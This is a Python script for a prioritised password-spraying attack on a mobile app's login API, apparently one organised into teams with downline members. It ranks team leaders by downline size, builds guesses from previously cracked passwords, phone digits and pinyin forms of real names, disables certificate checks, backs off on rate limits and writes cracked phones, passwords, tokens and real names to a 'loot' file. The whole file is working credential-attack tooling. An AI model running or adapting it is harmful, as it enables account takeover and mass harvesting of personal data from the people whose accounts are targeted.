#!/usr/bin/env python3
"""Team-LEADER priority spray: crack the parents that own the big teams first.

Why: ~94% of cracked member accounts are leaves and yield nothing. Only ~5.6% own a
team, but each team owner averages 27-50 named downline. Spraying a known parentId
hits 4.5-7.5% (vs 0.4% blind) and each hit drags out 30-50 realName records.

Usage:
    python3 leader_priority_spray.py <threads> [shard] [shards]

Inputs (all under OUT):
    parent_leaders_todo.json  [{id, phone, nick, realName, children_known, isAgent, welfarePool}, ...]
    named_login_hits.json     already-cracked phones (skipped)
    leader_done.txt / leader_done_s<N>.txt   resume markers
Output:
    named_hits_leader.json    JSONL hits, own partial file only (merged by the pipeline)

When sharding, PRE-SEED every leader_done_s<N>.txt with the unified leader_done.txt
first, otherwise each shard re-sprays the whole pool.

The DONE path must be computed AFTER argv parsing (module-level forward reference
raises NameError and the process dies silently in the log).
"""
import json
import re
import sys
import threading
import time
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from pathlib import Path

import requests
import urllib3

try:
    from pypinyin import Style, lazy_pinyin
except Exception:  # optional
    Style = None
    lazy_pinyin = None

urllib3.disable_warnings()

# ---- configure per engagement -------------------------------------------------
OUT = Path("/root/cases/<case>/loot")
API = "https://<origin-ip>"
ORIGIN = "https://<business-domain>"
# ------------------------------------------------------------------------------

HITS = OUT / "named_hits_leader.json"
CONC = int(sys.argv[1]) if len(sys.argv) > 1 else 24
SHARD = int(sys.argv[2]) if len(sys.argv) > 2 else 0
SHARDS = int(sys.argv[3]) if len(sys.argv) > 3 else 1
DONE = OUT / (f"leader_done_s{SHARD}.txt" if SHARDS > 1 else "leader_done.txt")

BASE = {
    "Host": ORIGIN.split("//")[-1], "Origin": ORIGIN, "Referer": ORIGIN + "/",
    "Content-Type": "application/json", "User-Agent": "okhttp/4.12",
    "version": "1.0.0", "system": "android",
}

TEAM_EQ = {"团队", "助理", "官方", "客服", "军团", "圆梦", "园梦", "复兴", "辉煌", "慈善",
           "中华", "领航", "百万", "为国", "为民", "共铸", "共筑", "共创", "振兴", "华夏",
           "东方", "天路", "总监", "经理", "导师", "老大", "老板", "老师", "群主", "助教",
           "交流", "引领", "俱乐部", "工作室", "负责人", "总会", "系统", "体系"}

from collections import Counter


def learn_top(n=14):
    c = Counter()
    for h in json.loads((OUT / "named_login_hits.json").read_text()):
        if h.get("password"):
            c[h["password"]] += 1
    return [p for p, _ in c.most_common(n)]


TOP = learn_top()


def clean_name(raw):
    """nick chain -> 2-4 hanzi real name. Team words only compared whole-segment."""
    parts = [p for p in re.split(r"[~～\-—–·\s]+", raw or "") if p]
    if not parts:
        return ""
    name = "".join(ch for ch in parts[0] if "\u4e00" <= ch <= "\u9fff")
    if name in TEAM_EQ:
        return ""
    if len(name) > 4:
        for tw in sorted(TEAM_EQ, key=len, reverse=True):
            if name.endswith(tw) and len(name) - len(tw) >= 2:
                name = name[:-len(tw)]
                break
        name = name[:4]
    return name if 2 <= len(name) <= 4 and name not in TEAM_EQ else ""


def candidates(t):
    phone = str(t["phone"])
    cands = list(TOP)
    if len(phone) >= 6:
        cands.append(phone[-6:])
    if len(phone) >= 8:
        cands.append(phone[-8:])
    cands.append(phone)
    rn = clean_name(t.get("nick")) or clean_name(t.get("realName"))
    if rn and lazy_pinyin:
        init = "".join(lazy_pinyin(rn, style=Style.FIRST_LETTER)).lower()
        full = "".join(lazy_pinyin(rn)).lower()
        for b in (init, full):
            if b:
                cands.extend([b + "123456", b + "123", b,
                              "a" + b + "123456", b.capitalize() + "123456"])
        sur = lazy_pinyin(rn[0])[0].lower()
        cands.extend([sur + "123456", sur + "888", sur + "666"])
    out, seen = [], set()
    for p in cands:
        if p and p not in seen and len(p) >= 4:
            seen.add(p)
            out.append(p)
    return out


def main():
    targets = json.loads((OUT / "parent_leaders_todo.json").read_text())
    cracked = {str(h["phone"]) for h in json.loads((OUT / "named_login_hits.json").read_text())
               if h.get("phone")}
    done = set(DONE.read_text().splitlines()) if DONE.exists() else set()
    done |= cracked

    pool, seenph = [], set()
    for t in targets:
        ph = str(t.get("phone") or "")
        if len(ph) != 11 or not ph.isdigit() or ph in done or ph in seenph:
            continue
        seenph.add(ph)
        pool.append(t)
    # highest known downline first: the whole point of this pool
    pool.sort(key=lambda t: -(t.get("children_known") or 0))
    mine = [t for i, t in enumerate(pool) if i % SHARDS == SHARD]
    print(f"leader shard={SHARD}/{SHARDS} targets={len(mine)} of pool={len(pool)} conc={CONC}", flush=True)
    if not mine:
        print("LEADER SPRAY nothing to do", flush=True)
        return

    lock = threading.Lock()
    hits = [0]

    def work(t):
        phone = str(t["phone"])
        s = requests.Session()
        s.verify = False
        for pw in candidates(t):
            hh = dict(BASE)
            hh["device"] = str(uuid.uuid4())  # device header is mandatory, else 401
            try:
                j = s.post(API + "/api/auth/login", headers=hh,
                           json={"phone": phone, "password": pw}, timeout=12).json()
            except Exception:
                time.sleep(0.3)
                continue
            c = j.get("code")
            data = j.get("data") if isinstance(j.get("data"), dict) else {}
            tok = data.get("token") or data.get("accessToken")
            if c in (0, 200) and tok:
                with lock:
                    with open(HITS, "a") as hf:
                        hf.write(json.dumps({
                            "phone": phone, "password": pw, "token": tok,
                            "realName": t.get("realName"), "nick": t.get("nick"),
                            "id": t.get("id"), "children_known": t.get("children_known"),
                            "isAgent": t.get("isAgent"), "src": "leader_spray",
                        }, ensure_ascii=False) + "\n")
                    hits[0] += 1
                    print(f"HIT {phone[:3]}****{phone[-4:]} children={t.get('children_known')} "
                          f"total={hits[0]}", flush=True)
                    with open(DONE, "a") as df:
                        df.write(phone + "\n")
                return True
            if c == 429:
                time.sleep(1.5)
                continue
        with lock:
            with open(DONE, "a") as df:
                df.write(phone + "\n")
        return False

    with ThreadPoolExecutor(max_workers=CONC) as ex:
        futs = {ex.submit(work, t): t for t in mine}
        for i, f in enumerate(as_completed(futs), 1):
            try:
                f.result()
            except Exception:
                pass
            if i % 100 == 0:
                print(f"progress {i}/{len(mine)} hits={hits[0]}", flush=True)
    print(f"LEADER SPRAY DONE hits={hits[0]}", flush=True)


if __name__ == "__main__":
    main()
